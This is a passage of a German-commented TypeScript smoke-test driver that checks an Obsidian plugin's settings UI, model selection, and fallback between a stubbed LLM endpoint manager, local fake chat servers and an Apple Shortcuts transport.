    await cdp.evaluate(`await app.vault.modify(app.vault.getAbstractFileByPath(${q(NOTE)}), ${q(vorher)}); return { ok: true };`).catch(() => null);
    await cdp.evaluate(`
      const f = app.vault.getAbstractFileByPath(${q(LOGBOOK_FOLDER)});
      if (f) await app.vault.delete(f, true);
      return { ok: true };
    `).catch(() => null);
    if (logbuchAn) await setPluginSetting(cdp, PLUGIN_ID, "logbookEnabled", false).catch(() => null);
    if (denkenAn) await stelleDenkenZurueck(cdp).catch(() => null);
    if (modellGeaendert) await cdp.evaluate(`const p = app.plugins.plugins[${q(PLUGIN_ID)}]; await p.llm.setModel(${q(modellVorwert)}); return { ok: true };`).catch(() => null);
  }
}

// --- M · LLM Endpoint Manager (optionale Fremd-Quelle, Task 5 Pilot) -------------------

/** Eigener Mini-HTTP-Server statt eines echten LLM-Servers oder des echten Manager-Plugins:
 *  M1-M3 pruefen die KONSUMENTEN-Seite (resolveEndpointSource/findEndpointManager in
 *  main.ts + settings-tab.ts), nicht den Manager selbst — der hat sein eigenes GUI-Smoke
 *  in llm-endpoint-manager/scripts/gui-smoke.ts (`startFakeEndpoint`, dort B1-B3). Diese
 *  Fassung beantwortet zusaetzlich POST /v1/chat/completions mit einem minimalen SSE-Strom,
 *  weil M2 einen echten Lauf braucht, nicht nur eine Erreichbarkeits-Probe.
 *
 *  Zweimal gebraucht (Fix-Runde M3-Nacharbeit, 2026-09-15): einmal als Manager-Endpunkt
 *  (M1/M2), einmal als lokaler Fallback-Endpunkt (M3) — deshalb `modelId` als Parameter statt
 *  fest verdrahtet, sonst waere ein Log-Eintrag nicht zuzuordnen, WELCHER Fake-Server eine
 *  Anfrage sah.
 *
 *  `lastModel()` (Review-Fund I5, Fix-Runde 3): bis dahin prueften M2/M3 nur `chatCalls() > 0`
 *  und DRUCKTEN einen erwarteten Modellnamen, ohne ihn wirklich zu pruefen — der Server hatte
 *  den Request-Body in der Hand und warf ihn weg. Der Body wird jetzt VOLLSTAENDIG eingesammelt
 *  (`req.on("data"/"end")`), BEVOR geantwortet wird — nicht nebenlaeufig dazu, sonst waere
 *  `lastModel()` ein Race gegen die eigene Antwort. */
interface FakeChatEndpoint { url: string; close: () => Promise<void>; chatCalls: () => number; lastModel: () => string | null }
/** Duenne Huelle ueber den zentralen Stub (`startLlmStub`): die Pruefpunkte lesen weiter `chatCalls()`/`lastModel()`.
 *  `lastModel()` kommt aus dem Mitschnitt; der Stub liest den Body vollstaendig, bevor er antwortet (kein Race, Review-Fund I5). */
async function startFakeChatEndpoint(modelId: string): Promise<FakeChatEndpoint> {
  const stub = await startLlmStub({ models: [modelId], standard: { text: "ok", model: modelId } });
  return {
    url: stub.url,
    close: () => stub.stop(),
    chatCalls: () => stub.zaehler().chat,
    lastModel: () => (stub.letzte("chat")?.json as { model?: string } | null)?.model ?? null,
  };
}

/** Injiziert eine FAKE `llm-endpoint-manager`-API in den Renderer — der Brief erlaubt
 *  ausdruecklich „Fake-API oder echtes Manager-Plugin" fuer M1. `findEndpointManager()`
 *  prueft nur die FORM (version===1 + alle Methoden als Funktion), keine Herkunft; ein
 *  echtes Manager-Plugin-Repo muesste dafuer nicht gebaut und deployt werden.
 *
 *  `config.model` (Review-Fund I5/C1, Fix-Runde 3): der ECHTE Manager setzt in
 *  `ResolvedEndpoint.config.model` zusaetzlich zu `defaultModel` denselben Wert
 *  (`llm-endpoint-manager/src/core/reachability.ts:39-40`) — das war genau das Feld, das
 *  `main.ts:220` vor dem C1-Fix eine vom Nutzer getroffene Modellwahl ueberschreiben liess.
 *  Ohne dieses Feld haette der Fake den Fehler nicht reproduziert und M2b waere ohne Wirkung
 *  gruen gewesen.
 *
 *  Vorherigen Registry-Eintrag sichern statt loeschen (Review-Fund I6): ein `app.plugins.
 *  plugins[MANAGER_PLUGIN_ID]`-Objekt kann Methoden/Klasseninstanzen tragen, die eine
 *  CDP-Rundreise ueber Node nicht ueberlebt (JSON.stringify wirft Funktionen weg) — deshalb
 *  wird NICHT nach Node zurueckgereicht, sondern im Renderer selbst auf `window` geparkt und
 *  von `removeFakeManager()` dort wieder eingesetzt. Heute (Staging-Vault ohne echten
 *  Manager) folgenlos; sobald der echte Manager in diesem Vault deployt wird, verhindert das
 *  einen Smoke-Lauf, der dessen Registrierung fuer den Rest der Sitzung zerstoert. */
async function installFakeManager(cdp: Cdp, url: string): Promise<void> {
  await installZentralFakeManager(cdp, {
    pluginId: MANAGER_PLUGIN_ID,
    endpunkte: [{ id: "fake-mgr-ep", label: "Fake Manager Endpoint", url, models: [MANAGER_DEFAULT_MODEL], defaultModel: MANAGER_DEFAULT_MODEL, configModel: "default" }],
  });
}

/** Entfernt den zentralen Fake-Manager und stellt den vorgefundenen Slot wieder her (auch auf dem Abbruchpfad aufrufbar). */
async function removeFakeManager(cdp: Cdp): Promise<void> {
  await entferneFakeManager(cdp, { pluginId: MANAGER_PLUGIN_ID });
}

/** Settings-Stelle: Modal (< 1.13) oder eigenes Fenster (>= 1.13) — uebernommen aus
 *  llm-endpoint-manager/scripts/gui-smoke.ts (dortige Herkunft: anysource-sideloader,
 *  2026-09-15). Obsidian 1.13 macht aus den Einstellungen ein eigenes Fenster ohne
 *  `window.app`; DOM-Pruefungen laufen deshalb ueber `stelle`, Zustands-Pruefungen (Plugin-
 *  Settings) immer ueber die Workspace-Verbindung `cdp`. */
interface SettingsStelle { cdp: Cdp; eigenesFenster: boolean; el: (ausdruck: string) => string }
async function settingsStelle(cdp: Cdp, port: number): Promise<SettingsStelle | null> {
  const alsModal = await cdp.evaluate<boolean>(`return Boolean(document.querySelector(".modal.mod-settings"));`);
  if (alsModal) {
    return {
      cdp,
      eigenesFenster: false,
      el: (ausdruck) => `(() => { const root = document.querySelector(".modal.mod-settings"); if (!root) return null; return (${ausdruck}) ?? null; })()`,
    };
  }
  const fenster = await attachTo("settings", port, REPO_NAME);
  if (!fenster) return null;
  return {
    cdp: fenster,
    eigenesFenster: true,
    // NICHT `document` als root: `Node.textContent` liefert fuer ein Document-Node per Spec
    // IMMER `null` (nur Element-/Text-Nodes tragen es) — ein `root.textContent`-Ausdruck waere
    // damit strukturell blind, egal wie lange gewartet wird. Gemessen 2026-09-15 an M1/M3:
    // `document.querySelectorAll(...)` fand die echten Elemente (stelleCount stimmte), aber
    // `document.textContent` blieb "" (bodyLen 0) selbst bei vollstaendig gerendertem Tab —
    // der vermutete Timing-Flake war keiner. `document.body` traegt textContent wie erwartet.
    el: (ausdruck) => `(() => { const root = document.body; return (${ausdruck}) ?? null; })()`,
  };
}

/** Ein NOCH offenes Einstellungen-Fenster (>=1.13) aus einem vorherigen `openSettings()`
 *  ist derselbe CDP-Ziel-Eintrag wie ein frisches — `attachTo("settings", …)` kann dann das
 *  ALTE (schon geschlossene, inhaltslose) Fenster treffen statt des neuen. Gemessen
 *  2026-09-15: `app.setting.close()` schliesst zwar das Fenster, aber `/json/list` fuehrt es
 *  noch kurz weiter — deshalb wird hier auf sein Verschwinden GEWARTET, bevor neu geoeffnet
 *  wird, statt sich auf einen festen Sleep zu verlassen. Das Ziel traegt die URL "about:blank"
 *  (kein `app://obsidian.md/...` wie die Workspace-Seite).
 */
async function warteAufGeschlosseneSettings(port: number, timeoutMs = 3000): Promise<void> {
  const bis = Date.now() + timeoutMs;
  for (;;) {
    try {
      const liste = (await fetch(`http://127.0.0.1:${port}/json/list`).then((r) => r.json())) as Array<{ type: string; url: string; title: string }>;
      const offen = liste.some((t) => t.type === "page" && t.url === "about:blank" && t.title.includes(REPO_NAME));
      if (!offen) return;
    } catch { return; }
    if (Date.now() > bis) return;
    await new Promise((r) => setTimeout(r, 200));
  }
}

async function openSettings(cdp: Cdp, port: number): Promise<SettingsStelle> {
  // Defensiv IMMER erst schliessen (auch wenn nichts offen war — dann no-op): der Grund
  // steht im Kommentar von warteAufGeschlosseneSettings.
  await schliesseEinstellungen(cdp);
  await warteAufGeschlosseneSettings(port);
  await cdp.evaluate(`
    app.setting.open();
    await new Promise((r) => setTimeout(r, 500));
    app.setting.openTabById(${q(PLUGIN_ID)});
    await new Promise((r) => setTimeout(r, 1000));
    return { ok: true };
  `);
  const stelle = await settingsStelle(cdp, port);
  if (!stelle) throw new Error("Kein Einstellungen-Fenster/Modal gefunden.");
  if (stelle.eigenesFenster) await requireVisible(stelle.cdp).catch(() => undefined);
  // Wartet zusaetzlich auf den Plugin-Namen im Tab-Body statt sich auf den festen Sleep oben
  // zu verlassen — billige Absicherung, seit der eigentliche Fehler (`document.textContent`
  // ist per Spec IMMER null, s. `settingsStelle`) behoben ist, kein Flake mehr bekannt.
  await pollUntil<{ ok: boolean }>(
    stelle.cdp,
    `return ${stelle.el(`root.textContent && root.textContent.includes(${q(t_pluginName())}) ? { ok: true } : null`)};`,
    5000,
    200,
  );
  return stelle;
}
/** "LingoTuner" — der Ueberschriften-Text der eigenen Settings-Gruppe, ohne den i18n-Import
 *  im Treiber zu ziehen (der laeuft im Renderer, nicht in Node). Fest verdrahtet, weil er
 *  hier nur als Existenz-Marker dient, nicht als gepruefter String. */
function t_pluginName(): string { return "LingoTuner"; }

async function closeSettings(cdp: Cdp, stelle: SettingsStelle): Promise<void> {
  if (stelle.eigenesFenster) stelle.cdp.close();
  else await schliesseEinstellungen(cdp);
}

async function stelleCount(stelle: SettingsStelle, selector: string): Promise<number> {
  const r = await stelle.cdp.evaluate<{ n: number | null }>(`return { n: ${stelle.el(`root.querySelectorAll(${q(selector)}).length`)} };`);
  return r.n ?? 0;
}

async function stelleText(stelle: SettingsStelle): Promise<string> {
  const r = await stelle.cdp.evaluate<{ t: string | null }>(`return { t: ${stelle.el(`root.textContent || ""`)} };`);
  return r.t ?? "";
}

const MANAGED_TEXT = ["Endpunkte kommen vom LLM Endpoint Manager", "Endpoints come from the LLM Endpoint Manager"];

/** H · Hilfe-Zeile (UI-STANDARD §8): die ERSTE Zeile des Settings-Tabs traegt einen Text-Knopf und
 *  den Icon-Knopf (`bug`, Tooltip als Name). Gemessen wird Position und Bedienung, nicht der
 *  Wortlaut — sprachfrei, damit der Punkt in einer EN- und einer DE-Instanz laeuft. */
async function pruefeHilfeZeile(cdp: Cdp, port: number): Promise<void> {
  console.log("\nH · Hilfe-Zeile in den Settings");
  let stelle: SettingsStelle | null = null;
  try {
    stelle = await openSettings(cdp, port);
    const hilfe = await stelle.cdp.evaluate<{ name: string; knoepfe: number; icon: string | null } | null>(
      `return ${stelle.el(`(() => {
        const erste = document.querySelector(".setting-item");
        if (!erste) return null;
        return {
          name: erste.querySelector(".setting-item-name")?.textContent?.trim() ?? "",
          knoepfe: erste.querySelectorAll("button").length,
          icon: erste.querySelector(".extra-setting-button")?.getAttribute("aria-label") ?? null,
        };
      })()`)};`,
    );
    record(
      "H1 Die Hilfe-Zeile steht als erste Zeile im Tab, mit Text-Knopf und Icon-Knopf",
      hilfe !== null && hilfe.name !== "" && hilfe.knoepfe === 1 && !!hilfe.icon,
      hilfe ? `erste Zeile „${hilfe.name}“ · Text-Knoepfe ${hilfe.knoepfe} · Icon „${hilfe.icon ?? "keiner"}“` : "kein Settings-DOM",
    );
  } catch (e) {
    record("H1 Die Hilfe-Zeile steht als erste Zeile im Tab, mit Text-Knopf und Icon-Knopf", false, `Fehler: ${(e as Error).message}`);
  } finally {
    if (stelle) await closeSettings(cdp, stelle);
  }
}

/** G1/G2: Das globale Modell ist abgeloest (Welle 17). Ein Altwert in der data.json steht nach dem Laden in der
 *  Endpunkt-Zeile, der Altschluessel ist aus der Datei verschwunden, die Einstellungen kennen weder eine Zeile
 *  „Model“ noch die Zeilenoption „global model“; die Modellwahl des Panels (`setModel`) schreibt die aktive Zeile,
 *  „Server waehlt“ leert sie. Gegenprobe: mit dem Build von vor Welle 17 sind beide Punkte rot. */
async function pruefeGlobalesModell(cdp: Cdp, port: number): Promise<void> {
  console.log("\nG · Globales Modell abgeloest");
  const NAME1 = "G1 Altwert wandert in die Zeile, kein globales Modell in den Einstellungen";
  const NAME2 = "G2 Panel-Modellwahl schreibt in die aktive Zeile, „Server waehlt“ leert sie";
  const ALTWERT = "smoke-altmodell";
  const pfad = `.obsidian/plugins/${PLUGIN_ID}/data.json`;
  const vor = await cdp.evaluate<{ roh: string | null }>(`return { roh: (await app.vault.adapter.exists(${q(pfad)})) ? await app.vault.adapter.read(${q(pfad)}) : null };`);
  let stelle: SettingsStelle | null = null;
  // Eigener Stub statt 127.0.0.1:1234: ohne erreichbaren Endpunkt schreibt setModel nichts, G2 war ohne laufendes LM Studio rot statt gemessen (Welle 38).
  const stubG = await startLlmStub({ models: [ALTWERT, "panel-wahl-smoke"], standard: { text: "ok", model: ALTWERT } });
  try {
    const roh = vor.roh === null ? {} : (JSON.parse(vor.roh) as Record<string, unknown>);
    const alt = { ...roh, endpoints: [{ url: stubG.url }], model: ALTWERT };
    const r = await cdp.evaluate<{ zeilenModell: unknown; altschluessel: boolean }>(`
      await app.vault.adapter.write(${q(pfad)}, ${q(JSON.stringify(alt))});
      await app.plugins.disablePlugin(${q(PLUGIN_ID)});
      await app.plugins.enablePlugin(${q(PLUGIN_ID)});
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      const gespeichert = JSON.parse(await app.vault.adapter.read(${q(pfad)}));
      return { zeilenModell: p.settings.endpoints[0]?.model, altschluessel: "model" in gespeichert || "model" in p.settings };
    `);
    stelle = await openSettings(cdp, port);
    const namen = await stelle.cdp.evaluate<{ n: string[] | null }>(`return { n: ${stelle.el(`[...root.querySelectorAll(".setting-item-name")].map((x) => (x.textContent ?? "").trim())`)} };`);
    const text = await stelleText(stelle);
    const keineOption = !/global model/i.test(text);
    const keineZeile = !(namen.n ?? []).some((n) => /^model(l)?$/i.test(n));
    record(NAME1, r.zeilenModell === ALTWERT && !r.altschluessel && keineOption && keineZeile,
      `Zeilen-Modell „${String(r.zeilenModell)}“ (erwartet „${ALTWERT}“), Altschluessel ${r.altschluessel ? "noch da" : "weg"}, Option „global model“ ${keineOption ? "weg" : "noch da"}, Zeile „Model“ ${keineZeile ? "weg" : "noch da"}`);
    const panel = await cdp.evaluate<{ gewaehlt: unknown; inUse: string; geleert: unknown; inUseLeer: string }>(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      await p.llm.setModel("panel-wahl-smoke");
      const gewaehlt = p.settings.endpoints[0]?.model;
      const inUse = p.llm.modelInUse();
      await p.llm.setModel("");
      return { gewaehlt, inUse, geleert: p.settings.endpoints[0]?.model, inUseLeer: p.llm.modelInUse() };
    `);
    record(NAME2, panel.gewaehlt === "panel-wahl-smoke" && panel.inUse === "panel-wahl-smoke" && (panel.geleert ?? "") === "",
      `Zeile nach Wahl „${String(panel.gewaehlt)}“, modelInUse „${panel.inUse}“; nach „Server waehlt“ Zeile „${String(panel.geleert ?? "")}“, modelInUse „${panel.inUseLeer}“`);
  } catch (e) {
    record(NAME1, false, `Fehler: ${(e as Error).message}`);
  } finally {
    if (stelle) await closeSettings(cdp, stelle);
    await cdp.evaluate(`
      await app.vault.adapter.write(${q(pfad)}, ${q(vor.roh ?? "{}")});
      await app.plugins.disablePlugin(${q(PLUGIN_ID)});
      await app.plugins.enablePlugin(${q(PLUGIN_ID)});
      return { ok: true };
    `).catch(() => null);
    await stubG.stop();
  }
}

/** M1-M3 (Task-5-Brief): Manager an → Settings zeigen den Baustein statt der lokalen Liste,
 *  ein Lauf geht an den Manager-Endpunkt; Manager aus → beides faellt auf lokal zurueck.
 *  M2/M3-Laeufe nutzen `laufeTune` (bereits fuer Teil C vorhanden) — dieselbe Mutation
 *  (`.okit-prompt-panel-send` klicken, auf `.okit-prompt-panel-status` is-ok/is-error warten), nur mit anderer Quelle
 *  darunter. Kein eigener try/finally je Punkt: alles haengt an DERSELBEN Fake-Instanz
 *  (Server + injizierte API), ein einziger auesserer try/finally raeumt beides auf. */
async function pruefeManager(cdp: Cdp, port: number): Promise<void> {
  console.log("\nM · LLM Endpoint Manager (optionale Fremd-Quelle)");
  let fake: FakeChatEndpoint | null = null;
  let localFake: FakeChatEndpoint | null = null;
  let stelle: SettingsStelle | null = null;
  // Muss zurueckgeschrieben werden, falls M3 die lokale Liste testweise umbiegt — main()
  // fuehrt nach pruefeManager() nur noch einen Skip-Marker und das Aufraeumen aus (Stand
  // 2026-09-15 in main() geprueft), aber ein Treiber, der die Vault-Settings anders verlaesst
  // als er sie vorfand, ist ein Rueckstand fuer den naechsten Lauf.
  let vorherEndpoints: unknown = null;
  const REST = [
    "M1 Settings zeigen den Manager statt der lokalen Liste",
    "M2 Lauf nutzt den Manager-Endpunkt und das Default-Modell",
    "M2b Manager-Lauf nutzt gewaehltes Modell, nicht den Endpunkt-Default (C1)",
    "M3 Manager aus → lokale Liste in Settings und im Lauf",
    "M4 Abgeschalteter Manager-Endpunkt: die Meldung nennt den Grund statt „kein Endpunkt“",
  ];
  try {
    fake = await startFakeChatEndpoint(MANAGER_DEFAULT_MODEL);
    console.log(`  Fake-Manager-Endpunkt: ${fake.url}`);
    await installFakeManager(cdp, fake.url);

    // M1 — Settings zeigen den Manager-Baustein (Text + Import-Knopf), kein .okit-ep-row
    // (der Marker des lokalen Listen-Editors, siehe vendor/kit-obsidian/endpoint-list.ts).
    stelle = await openSettings(cdp, port);
    const body = await stelleText(stelle);
    const managed = MANAGED_TEXT.some((s) => body.includes(s));
    const localRows = await stelleCount(stelle, ".okit-ep-row");
    record(REST[0]!, managed && localRows === 0, `managed-Text ${managed ? "da" : "fehlt"}, ${localRows} lokale Endpunkt-Zeilen`);
    await closeSettings(cdp, stelle);
    stelle = null;

    // M2 — ein Lauf nutzt den Manager-Endpunkt (Fake-Server sieht POST /v1/chat/completions)
    // und das Default-Modell (kein choice.model gesetzt → modelOf() faellt auf defaultModel).
    // Review-Fund I5: geprueft wird jetzt das TATSAECHLICH empfangene Modell (`lastModel()`),
    // nicht nur die Aufrufzahl — vorher haette C1 (ep.model ueberschreibt activeModel) hier
    // still durchgehen koennen, weil der Fake den Body warf.
    const okM2 = await laufeTune(cdp);
    const calls = fake.chatCalls();
    const modellM2 = fake.lastModel();
    record(REST[1]!, okM2 && calls > 0 && modellM2 === MANAGER_DEFAULT_MODEL,
      okM2 ? `Fake-Server sah ${calls} POST /v1/chat/completions, Modell ${JSON.stringify(modellM2)} (erwartet ${JSON.stringify(MANAGER_DEFAULT_MODEL)})`
           : `Lauf lieferte kein Ergebnis (Status: ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}), Fake-Server-Aufrufe: ${calls}`);

    // M2b — Review-Fund C1: `ep.model` (im echten Manager == `defaultModel`, s.
    // `installFakeManager`-Kommentar) darf eine vom Nutzer im `choice.model` getroffene Wahl
    // NICHT ueberschreiben. Setzt `choice.model` auf einen Wert, der sich vom Default
    // unterscheidet, und prueft, dass GENAU DIESER beim Fake-Server ankommt — das ist der
    // eigentliche Beweis fuer den Fix, nicht nur "ein Lauf war gruen".
    const gewaehltesModell = `${MANAGER_DEFAULT_MODEL}-CHOICE`;
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.choice = { ...p.settings.choice, model: ${q(gewaehltesModell)} };
      await p.saveSettings();
      await p.llm.resolve();
      return { ok: true };
    `);
    const okM2b = await laufeTune(cdp);
    const modellM2b = fake.lastModel();
    record(REST[2]!, okM2b && modellM2b === gewaehltesModell,
      okM2b ? `Fake-Server sah Modell ${JSON.stringify(modellM2b)}, erwartet ${JSON.stringify(gewaehltesModell)}`
            : `Lauf lieferte kein Ergebnis (Status: ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`);
    // choice zuruecksetzen: sonst liest M3s LOKALER Lauf denselben choice.model (modelOf()
    // prueft choice VOR localModel, unabhaengig vom Manager) und sein lastModel()-Check faellt
    // auf ein falsches "erwartet" herein, das gar nicht der Grund waere.
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.choice = {};
      await p.saveSettings();
      return { ok: true };
    `);

    // M4 — Kit 0.60.0: `resolveEndpointSource` behaelt bei einer ausdruecklichen Wahl den Grund `disabled`, und `tune()` zeigt
    // den Kit-Text dazu. Vorher kam `no-endpoint` an und der Zweig fuer `secret-missing` war toter Code. Gemessen wird die Meldung,
    // die der Nutzer sieht (Notice), nicht der Wert der Aufloesung.
    // Nur der abgeschaltete Endpunkt im Manager: gaebe es einen zweiten, wuerde die verwaiste Wahl automatisch dorthin ausweichen
    // (Aufloesung mit Grund UND Config) und der Lauf ginge durch. Der Fake-Slot wird danach wieder wie bei M1–M3 eingebaut.
    await installZentralFakeManager(cdp, {
      pluginId: MANAGER_PLUGIN_ID,
      endpunkte: [{ id: "fake-mgr-off", label: "Fake Manager Disabled", url: fake.url, models: [MANAGER_DEFAULT_MODEL], defaultModel: MANAGER_DEFAULT_MODEL, configModel: "default", enabled: false }],
    });
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.choice = { endpointId: "fake-mgr-off" };
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    // Der Fremdaufruf ueber die API bleibt still (keine Meldung im Fenster); den Grund nennt die Meldung des Laufs aus dem Panel.
    const grund = await cdp.evaluate<{ reason: string | null; ok: boolean }>(`
      document.querySelectorAll(".notice").forEach((e) => e.remove());
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      const r = await p.llm.resolve();
      const t = await p.api.tune("Bitte kuerzen", { directness: 0, context: 0, social: 2, semantics: 0 });
      await new Promise((x) => setTimeout(x, 500));
      return { reason: r.reason ?? null, ok: t.ok };
    `);
    const nachApi = await notices(cdp);
    await cdp.evaluate(`
      app.plugins.plugins[${q(PLUGIN_ID)}].settings.lastDials = { directness: 0, context: 0, social: 2, semantics: 0 };
      app.commands.executeCommandById(${q(`${PLUGIN_ID}:start-tuning`)});
      await new Promise((x) => setTimeout(x, 2000));
      return { ok: true };
    `);
    const meldungen = await notices(cdp);
    const textDisabled = "switched off in the LLM Endpoint Manager";
    record(REST[4]!, grund.reason === "disabled" && !grund.ok && !nachApi.includes(textDisabled) && meldungen.includes(textDisabled),
      `Aufloesung reason ${JSON.stringify(grund.reason)}, Lauf ok: ${grund.ok}, Notices nach API ${JSON.stringify(nachApi.slice(0, 80))}, nach Panel-Lauf ${JSON.stringify(meldungen.slice(0, 160))}`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.choice = {};
      await p.saveSettings();
      return { ok: true };
    `);
    await installFakeManager(cdp, fake.url);
    await cdp.evaluate(`const p = app.plugins.plugins[${q(PLUGIN_ID)}]; p.llm.invalidate(); await p.llm.resolve(); return { ok: true };`);

    // M3 — Manager "deaktivieren" (Analog zu disablePlugin, s. removeFakeManager) → Settings
    // fallen auf die lokale Liste zurueck, ein Lauf nutzt wieder den lokalen Endpunkt.
    //
    // Der lokale Lauf haengt NICHT am echten LM-Studio-Server auf ENDPOINT (:1234) — das ist
    // dieselbe Umgebungssache, die C1 rot macht (Modelle gelistet, Chat-Aufruf trotzdem
    // abgelehnt), und ein M3 mit dieser Abhaengigkeit ist "nichts gemessen", nicht "geprueft"
    // (Review-Fund, Fix-Runde M3-Nacharbeit 2026-09-15). Stattdessen ein ZWEITER Fake-Server
    // (dieselbe Bauart wie fuer M1/M2, eigener Modellname) — die lokale Endpunkt-Liste zeigt
    // waehrend der Messung testweise auf ihn und wird danach zurueckgeschrieben, statt die
    // Vault-Fixture dauerhaft zu aendern.
    await removeFakeManager(cdp);
    stelle = await openSettings(cdp, port);
    const bodyNach = await stelleText(stelle);
    const managedNach = MANAGED_TEXT.some((s) => bodyNach.includes(s));
    const localRowsNach = await stelleCount(stelle, ".okit-ep-row");
    await closeSettings(cdp, stelle);
    stelle = null;
    const settingsZurueck = !managedNach && localRowsNach > 0;

    localFake = await startFakeChatEndpoint(LOCAL_FALLBACK_MODEL);
    console.log(`  Fake-Lokal-Endpunkt: ${localFake.url}`);
    vorherEndpoints = (await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`)).eps;
    // model auf dem Endpunkt-Eintrag selbst (nicht settings.model): das ist die lokale
    // Pro-Endpunkt-Ueberschreibung, die C1s Fix fuer den lokalen Pfad ausdruecklich WEITER
    // gewinnen laesst (\`this.endpointSource === "local" && ep.model ? ep.model : ...\`) —
    // ohne sie waere settings.model ("" im Fixture, "Server waehlt") das einzig Erwartbare,
    // und der Modell-Check unten haette nichts Sinnvolles zu pruefen.
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(localFake.url)}, model: ${q(LOCAL_FALLBACK_MODEL)} }];
      await p.saveSettings();
      // llm.invalidate(): die Verbindung merkt die lokale Aufloesung bis dahin — ohne die Invalidierung wuerde der naechste Lauf den
      // laengst gecachten ECHTEN :1234-Endpunkt aus dem allerersten onload() weiterverwenden,
      // die neue Liste bliebe wirkungslos.
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    const okLokal = await laufeTune(cdp);
    const lokaleCalls = localFake.chatCalls();
    const modellLokal = localFake.lastModel();
    record(REST[3]!, settingsZurueck && okLokal && lokaleCalls > 0 && modellLokal === LOCAL_FALLBACK_MODEL,
      `managed-Text ${managedNach ? "noch da" : "weg"}, ${localRowsNach} lokale Zeilen, lokaler Lauf gegen Fake-Server ${okLokal ? "ok" : "fehlgeschlagen"} (${lokaleCalls} POST /v1/chat/completions, Modell ${JSON.stringify(modellLokal)}, erwartet ${JSON.stringify(LOCAL_FALLBACK_MODEL)})`);
  } catch (e) {
    for (const n of REST) {
      if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
    }
  } finally {
    if (stelle) await closeSettings(cdp, stelle);
    await removeFakeManager(cdp).catch(() => null);
    if (vorherEndpoints !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        if (!p) return { ok: false };
        p.settings.endpoints = ${JSON.stringify(vorherEndpoints)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    if (fake) await fake.close().catch(() => undefined);
    if (localFake) await localFake.close().catch(() => undefined);
  }
}

const APPLE_ENDPOINT_ID = "fake-apple";
const APPLE_LABEL = "Apple Intelligence (on-device)";
const APPLE_SHORTCUT = "Smoke Apple LLM";
/** Kurz, damit der Timeout-Pfad (S5) in Sekunden laeuft — die Client-Frist richtet sich nach ihr (+10 s). */
const APPLE_SHORTCUT_TIMEOUT_MS = 3000;

/** Fake-Manager mit ZWEI Endpunkten: einem HTTP-Endpunkt und dem Apple-Endpunkt (Transport `shortcuts`), ueber den
 *  zentralen Fake-Manager. Der filtert `list(filter)` wie der echte Manager nach `filter.transports` mit Default `["http"]`
 *  (Spiegel von llm-endpoint-manager/scripts/gui-smoke.ts G2) — S1 misst genau das, damit der Fake nicht still alles
 *  liefert und S2 gruen wird, ohne dass das Opt-in je gebraucht wurde (CORE-TEST-12). */
async function installAppleManager(cdp: Cdp, httpUrl: string): Promise<void> {
  await installZentralFakeManager(cdp, {
    pluginId: MANAGER_PLUGIN_ID,
    endpunkte: [
      { id: "fake-http", label: "Fake HTTP Endpoint", url: httpUrl, models: [MANAGER_DEFAULT_MODEL], defaultModel: MANAGER_DEFAULT_MODEL, configModel: "default" },
      { id: APPLE_ENDPOINT_ID, label: APPLE_LABEL, url: "apple-shortcuts://on-device", transport: "shortcuts", shortcut: { name: APPLE_SHORTCUT, timeoutMs: APPLE_SHORTCUT_TIMEOUT_MS } },
    ],
  });
}

/** S1–S5 · Apple-Intelligence-Endpunkt (Welle 14): Auswahl im Baustein, Transportwahl, Kurzbefehl-URL,
 *  Fehlerpfad. Ein echter Rundlauf (Kurzbefehle-App antwortet) ist nur am Geraet moeglich — ehrliche
 *  Grenze, kein Pruefpunkt; `window.open` ist gestubbt, damit die Zweitinstanz die App nie oeffnet. */
async function pruefeApple(cdp: Cdp, port: number): Promise<void> {
  console.log("\nS · Apple-Intelligence-Endpunkt (Kurzbefehl-Transport)");
  const NAMEN = [
    "S1 Fake-Manager liefert den Apple-Endpunkt nur bei Opt-in",
    "S2 Dropdown zeigt „Apple Intelligence (on-device)“",
    "S3 Wahl → Quelle traegt transport shortcuts",
    "S4 Lauf oeffnet die shortcuts://-URL mit dem gefalteten Prompt",
    "S5 Zeitueberschreitung des Kurzbefehls zeigt die Kurzbefehl-Meldung",
  ];
  let fake: FakeChatEndpoint | null = null;
  let stelle: SettingsStelle | null = null;
  let stubGesetzt = false;
  try {
    fake = await startFakeChatEndpoint(MANAGER_DEFAULT_MODEL);
    await installAppleManager(cdp, fake.url);

    const listen = await cdp.evaluate<{ ohne: string[]; mit: string[] }>(`
      const api = app.plugins.plugins[${q(MANAGER_PLUGIN_ID)}].api;
      return { ohne: api.list({ capability: "chat" }).map((e) => e.id), mit: api.list({ capability: "chat", transports: ["http", "shortcuts"] }).map((e) => e.id) };
    `);
    record(NAMEN[0]!, listen.ohne.length === 1 && !listen.ohne.includes(APPLE_ENDPOINT_ID) && listen.mit.includes(APPLE_ENDPOINT_ID),
      `ohne Opt-in ${JSON.stringify(listen.ohne)}, mit Opt-in ${JSON.stringify(listen.mit)}`);

    // S2 — der Baustein bietet den Apple-Endpunkt an (transports-Option im Settings-Tab)
    stelle = await openSettings(cdp, port);
    const optionen = await stelle.cdp.evaluate<{ o: string[] | null }>(
      `return { o: ${stelle.el(`[...root.querySelectorAll("select option")].map((o) => o.textContent || "")`)} };`);
    const hatApple = (optionen.o ?? []).some((o) => o.includes(APPLE_LABEL));
